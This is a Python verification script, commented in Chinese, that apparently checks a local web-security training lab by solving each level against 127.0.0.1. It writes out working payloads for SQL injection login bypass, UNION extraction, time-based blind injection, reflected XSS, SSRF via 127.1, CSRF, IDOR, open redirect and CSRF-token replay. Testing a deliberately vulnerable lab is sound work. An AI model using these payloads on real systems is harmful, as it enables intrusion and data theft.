#!/usr/bin/env python3
"""verify.py：模拟真实攻击，逐关打一遍，检查服务器是否真的判定通过。

用法：
    python3 verify.py            # 先清空进度再逐关验证（推荐）
    python3 verify.py --keep     # 保留已有进度，只测能不能打通
"""
import http.cookiejar
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

import core
import levels

BASE = "http://127.0.0.1:65415"
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
results = {}


def get(path, **q):
    url = BASE + path + ("?" + urllib.parse.urlencode(q) if q else "")
    return op.open(url, timeout=15).read().decode("utf-8", "replace")


def post(path, **data):
    req = urllib.request.Request(BASE + path,
                                 data=urllib.parse.urlencode(data).encode())
    return op.open(req, timeout=15).read().decode("utf-8", "replace")


def passed(lid):
    return core.is_passed(lid)


def record(lid, ok, note=""):
    results[lid] = ok
    print(("  [通过] " if ok else "  [失败] ") + levels.LEVELS[lid]["title"] + ("  " + note if note else ""))
    if not ok:
        raise SystemExit("停在 %s，后面的关不再继续。" % lid)


# ---------------- 1 SQL 登录绕过 ----------------
def lv_sqli():
    get("/l/sqli-login")
    post("/l/sqli-login", u="' OR 1=1-- ", p="whatever")
    record("sqli-login", passed("sqli-login"), "payload: username=' OR 1=1-- ")


# ---------------- 2 UNION ----------------
def lv_union():
    html = get("/l/union", id="0 UNION SELECT id, name, flag FROM secrets")
    m = re.search(r"flag\{union_[0-9a-f]+\}", html)
    if not m:
        record("union", False, "页面里没拖出 flag")
    post("/l/union", secret=m.group(0))
    record("union", passed("union"), "拖出并提交 " + m.group(0))


# ---------------- 3 时间盲注 ----------------
def lv_blind():
    secret = ""
    for i in (1, 2, 3):
        for c in "0123456789abcdef":
            p = (" AND (CASE WHEN (SELECT substr(secret,%d,1) FROM blind_secret)='%s' "
                 "THEN sleep(0.5) ELSE 0 END)" % (i, c))
            t = time.time()
            op.open(BASE + "/l/blind?id=1" + urllib.parse.quote(p), timeout=15).read()
            if time.time() - t > 0.35:
                secret += c
                break
    if len(secret) != 3:
        record("blind", False, "没有挖出 3 位密钥")
    post("/l/blind", secret=secret)
    record("blind", passed("blind"), "耗时判断挖出密钥 %s" % secret)


# ---------------- 4/9 XSS ----------------
def lv_xss(lid):
    html = get("/l/" + lid)
    m = re.search(r"回调 token：<code>(x[0-9a-f]+)</code>", html)
    if not m:
        record(lid, False, "页面上找不到 token")
    tok = m.group(1)
    payload = '<img src=x onerror="fetch(\'/l/beacon?l=%s&t=%s\')">' % (lid, tok)
    html = get("/l/" + lid, q=payload)
    if payload not in html:
        record(lid, False, "回显被过滤了")
    # 没有浏览器，就模拟「JS 执行后发出的回调请求」：这一步等价于浏览器跑 onerror
    body = get("/l/beacon", l=lid, t=tok)
    record(lid, passed(lid) and "ok" in body, "payload 注入 + 回调（模拟浏览器执行 JS）")


# ---------------- 5 SSRF ----------------
def lv_ssrf():
    html = get("/l/ssrf", url="http://127.1:65416/secret")
    m = re.search(r"internal-[0-9a-f]+", html)
    if not m:
        record("ssrf", False, "没拿到内网密钥")
    post("/l/ssrf", key=m.group(0))
    record("ssrf", passed("ssrf"), "用 127.1 绕过滤，拿到 %s" % m.group(0))


# ---------------- 6 CSRF ----------------
def lv_csrf():
    get("/l/csrf")
    post("/l/csrf", act="save",
         html='<img src="/l/csrf/set?name=attacker-was-here" width=1 height=1>')
    post("/l/csrf", act="visit")
    record("csrf", passed("csrf"), "机器人跟着 <img> 改了受害者昵称")


# ---------------- 7 IDOR ----------------
def lv_idor():
    html = get("/l/idor", user_id="1")
    m = re.search(r"flag\{idor_[0-9a-f]+\}", html)
    if not m:
        record("idor", False, "读不到 user_id=1 的内容")
    post("/l/idor", secret=m.group(0))
    record("idor", passed("idor"), "改 URL 数字读到 %s" % m.group(0))


# ---------------- 8 开放重定向 ----------------
def lv_redirect():
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k):
            return None
    o = urllib.request.build_opener(NoRedirect,
                                    urllib.request.HTTPCookieProcessor(cj))
    try:
        resp = o.open(BASE + "/l/redirect?next=//example.com")
        code, loc = resp.status, resp.headers.get("Location", "")
    except urllib.error.HTTPError as e:
        code, loc = e.code, e.headers.get("Location", "")
    ok = code == 302 and (loc.startswith("//") or "://" in loc)
    record("redirect", passed("redirect") and ok, "302 Location: %s" % loc)


# ---------------- 10 CSRF Token ----------------
def lv_token():
    src = get("/l/token?src=1")
    m = re.search(r"name='token' value='([0-9a-f]+)'", src)
    if not m:
        record("token", False, "源码里找不到 token")
    sid = [c.value for c in cj if c.name == "sid"][0]
    req = urllib.request.Request(
        BASE + "/l/token/save",
        data=urllib.parse.urlencode({"token": m.group(1), "value": "vault-open"}).encode(),
        headers={"Cookie": "sid=" + sid})
    body = op.open(req).read().decode()
    record("token", passed("token"), "用 sid+t上token 构造 POST，服务器接受")


def main():
    core.init_db()
    if "--keep" not in sys.argv:
        with core.db() as c:
            c.execute("DELETE FROM progress")
        core.state_set("streak", "0")
    print("开始逐关验证（服务需已启动：python3 lab.py）")
    print("说明：XSS 两关没有真浏览器，用「页面回显 + 直接请求回调地址」模拟 JS 执行这一步。\n")
    for fn in (lv_sqli, lv_union, lv_blind, lambda: lv_xss("xss-reflect"), lv_ssrf,
               lv_csrf, lv_idor, lv_redirect, lambda: lv_xss("xss-filter"), lv_token):
        try:
            fn()
        except SystemExit:
            raise
        except Exception as e:
            print("  [异常] %s" % e)
            results[len(results)] = False
    total = len(levels.ORDER)
    ok = sum(1 for i in levels.ORDER if core.is_passed(i))
    print("\n结果：%d/%d 关通过" % (ok, total))
    for i in levels.ORDER:
        print("  %s %s" % ("✅" if core.is_passed(i) else "❌", levels.LEVELS[i]["title"]))
    sys.exit(0 if ok == total else 1)


if __name__ == "__main__":
    main()
